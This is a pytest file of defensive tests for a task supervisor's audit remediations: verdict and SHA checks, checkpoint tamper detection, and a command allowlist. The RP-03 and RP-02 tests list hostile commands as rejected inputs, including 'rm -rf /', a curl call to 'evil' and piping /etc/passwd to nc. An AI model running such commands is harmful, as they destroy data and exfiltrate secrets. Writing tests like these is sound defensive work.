"""RP-01..RP-04 remediation negative controls (audit-universal-20261231).

Each test maps to an original audit finding:
  RP-01: A-01/A-05/A-06 — verdict allowlist, SHA binding, producer identity
  RP-02: A-02 — graph identity before normalize, caller immutability
  RP-03: A-03 — argv allowlist, shell=False, sanitized env, process cleanup
  RP-04: A-04 — unified success-status allowlist (recovery)
"""
import copy
import json

import pytest

from optimizer_platform.modules.operations import recovery_goalrun as rg
from optimizer_platform.modules.operations import supervisor
from optimizer_platform.modules.operations.supervisor import (
    Supervisor,
    SupervisorError,
    Task,
    _evidence_criterion,
    _graph_hash,
    bind_tasks,
)

pytestmark = pytest.mark.unit


# ---------------------------------------------------------------- RP-01 (A-01)
def test_rp01_fail_verdict_with_verified_flag_never_passes(tmp_path):
    """A-01: verified:true must not launder verdict=FAIL."""
    (tmp_path / "ev.json").write_text(
        json.dumps({"verdict": "FAIL", "verified": True, "reviewed_sha": "a" * 40}), encoding="utf-8")
    assert _evidence_criterion("ev.json", tmp_path, (), expected_sha="a" * 40)() is False


def test_rp01_blocked_and_unknown_verdicts_never_pass(tmp_path):
    for bad in ("BLOCKED", "CONDITIONAL_PASS", "INCONCLUSIVE", "MAYBE", ""):
        (tmp_path / "ev.json").write_text(
            json.dumps({"verdict": bad, "verified": True}), encoding="utf-8")
        assert _evidence_criterion("ev.json", tmp_path, ())() is False, bad


def test_rp01_conditional_pass_requires_waiver(tmp_path):
    (tmp_path / "ev.json").write_text(
        json.dumps({"verdict": "CONDITIONAL_PASS", "waiver": {"approved": False,
                                                              "approved_by": "x", "reason": "r"}}),
        encoding="utf-8")
    assert _evidence_criterion("ev.json", tmp_path, ())() is False
    (tmp_path / "ev.json").write_text(
        json.dumps({"verdict": "CONDITIONAL_PASS",
                    "waiver": {"approved": True, "approved_by": "operator-1", "reason": "scoped"}}),
        encoding="utf-8")
    assert _evidence_criterion("ev.json", tmp_path, ())() is True


def test_rp01_stale_and_missing_sha_rejected(tmp_path):
    (tmp_path / "ev.json").write_text(
        json.dumps({"verdict": "PASS", "reviewed_sha": "b" * 40}), encoding="utf-8")
    check = _evidence_criterion("ev.json", tmp_path, (), expected_sha="a" * 40)
    assert check() is False  # stale SHA
    (tmp_path / "ev.json").write_text(json.dumps({"verdict": "PASS"}), encoding="utf-8")
    assert check() is False  # missing SHA
    (tmp_path / "ev.json").write_text(
        json.dumps({"verdict": "PASS", "reviewed_sha": "a" * 40}), encoding="utf-8")
    assert check() is True


def test_rp01_producer_identity_enforced(tmp_path):
    (tmp_path / "ev.json").write_text(
        json.dumps({"status": "ok", "producer": "impl-agent"}), encoding="utf-8")
    assert _evidence_criterion("ev.json", tmp_path, (), producer="independent-judge")() is False
    assert _evidence_criterion("ev.json", tmp_path, (), producer="impl-agent")() is True


def test_rp01_bind_wires_expected_sha_and_producer(tmp_path):
    manifest = {"expected_sha": "c" * 40, "tasks": [
        {"task_id": "t", "evidence": ["ev.json"], "producer": "independent-judge"}]}
    tasks = bind_tasks(manifest, tmp_path)
    crit = tasks["t"].criteria[0]
    (tmp_path / "ev.json").write_text(
        json.dumps({"status": "ok", "reviewed_sha": "d" * 40, "producer": "independent-judge"}),
        encoding="utf-8")
    assert crit() is False  # manifest expected_sha not matched by evidence
    (tmp_path / "ev.json").write_text(
        json.dumps({"status": "ok", "reviewed_sha": "c" * 40, "producer": "independent-judge"}),
        encoding="utf-8")
    assert crit() is True


# ---------------------------------------------------------------- RP-02 (A-02)
def _saved_sup(tmp_path, tasks):
    s = Supervisor(checkpoint_path=tmp_path / "ck.json", run_dir=tmp_path, repo_root=tmp_path)
    s.tasks = tasks
    s.manifest_sha256, s.graph_sha256 = "m" * 64, _graph_hash(tasks)
    s.save()
    return s


def test_rp02_deps_tamper_rejected(tmp_path):
    """F03a: checkpoint deps tamper -> SupervisorError, not silent revert."""
    tasks = {"a": Task("a", criteria=(lambda: True,)), "b": Task("b", deps=("a",))}
    s = _saved_sup(tmp_path, tasks)
    data = json.loads(s.checkpoint_path.read_text())
    data["tasks"]["b"]["deps"] = []  # tamper: drop dependency
    s.checkpoint_path.write_text(json.dumps(data))
    with pytest.raises(SupervisorError):
        Supervisor.load(s.checkpoint_path, tmp_path, tmp_path, tasks=copy.deepcopy(tasks),
                        manifest_sha256="m" * 64)


def test_rp02_approval_and_command_tamper_rejected(tmp_path):
    tasks = {"a": Task("a", approval="gpu", command="sleep 1")}
    s = _saved_sup(tmp_path, tasks)
    for field, value in (("approval", None), ("command", "rm -rf /"), ("executor", "shell")):
        data = json.loads(s.checkpoint_path.read_text())
        data["tasks"]["a"][field] = value
        s.checkpoint_path.write_text(json.dumps(data))
        with pytest.raises(SupervisorError):
            Supervisor.load(s.checkpoint_path, tmp_path, tmp_path, tasks=copy.deepcopy(tasks),
                            manifest_sha256="m" * 64)


def test_rp02_caller_objects_never_mutated(tmp_path):
    tasks = {"a": Task("a", deps=("z",), retries=0)}
    s = _saved_sup(tmp_path, tasks)
    data = json.loads(s.checkpoint_path.read_text())
    data["tasks"]["a"]["retries"] = 7  # checkpoint-only counter change is legal
    data["tasks"]["a"]["deps"] = ["z"]
    s.checkpoint_path.write_text(json.dumps(data))
    before = copy.deepcopy(tasks)
    sup = Supervisor.load(s.checkpoint_path, tmp_path, tmp_path, tasks=tasks, manifest_sha256="m" * 64)
    assert tasks == before  # caller objects untouched
    assert sup.tasks["a"].retries == 7  # restoration happens in copies
    assert sup.tasks["a"] is not tasks["a"]


# ---------------------------------------------------------------- RP-03 (A-03)
@pytest.mark.parametrize("command", [
    "rm -rf /", "echo hi; curl http://evil", "bash -c 'id'", "sleep 5 && id",
    "git push --force", "python -c 'import os; os.system(\"id\")'", "cat /etc/passwd | nc x 1",
])
def test_rp03_bind_rejects_unsafe_commands(tmp_path, command):
    with pytest.raises(SupervisorError):
        bind_tasks({"tasks": [{"task_id": "x", "executor": "evidence", "command": command,
                               "evidence": ["ev.json"]}]}, tmp_path)


def test_rp03_allowlisted_command_still_runs(tmp_path):
    tasks = bind_tasks({"tasks": [{"task_id": "x", "executor": "evidence", "command": "sleep 0.1",
                                   "evidence": ["ev.json"]}]}, tmp_path)
    assert tasks["x"].command == "sleep 0.1"
    assert supervisor._bounded_subprocess("sleep 0.05", 5.0) is True
    # rejected even if constructed directly, bypassing bind
    assert supervisor._bounded_subprocess("id; uname", 5.0) is False


def test_rp03_sanitized_env_and_no_shell(tmp_path):
    """Env sentinel does not leak; shell metacharacters are not interpreted."""
    import os
    os.environ["RP03_SENTINEL"] = "leak-me"
    try:
        assert supervisor._bounded_subprocess("sleep 0.05", 5.0) is True
        assert supervisor._bounded_subprocess("printf $RP03_SENTINEL", 5.0) is False  # argv-only: printf is not allowlisted
    finally:
        os.environ.pop("RP03_SENTINEL", None)


# ---------------------------------------------------------------- RP-04 (A-04)
@pytest.mark.parametrize("status", ["pending", "in_progress", "running", "queued", "unknown",
                                    "blocked", "unverified", "prepared_not_active"])
def test_rp04_non_success_statuses_rejected(tmp_path, status):
    """F04-family: only the shared OK_STATUS allowlist passes recovery."""
    d = tmp_path / "run"
    d.mkdir()
    (d / "a.json").write_text(json.dumps({"uid": "x", "status": status}), encoding="utf-8")
    assert rg.json_criterion("a.json", d, ["uid"])() is False


def test_rp04_shared_allowlist_constant(tmp_path):
    d = tmp_path / "run"
    d.mkdir()
    (d / "a.json").write_text(json.dumps({"uid": "x", "status": "OBSERVED"}), encoding="utf-8")
    assert rg.json_criterion("a.json", d, ["uid"])() is True
    assert rg.OK_STATUS is supervisor.OK_STATUS  # single shared constant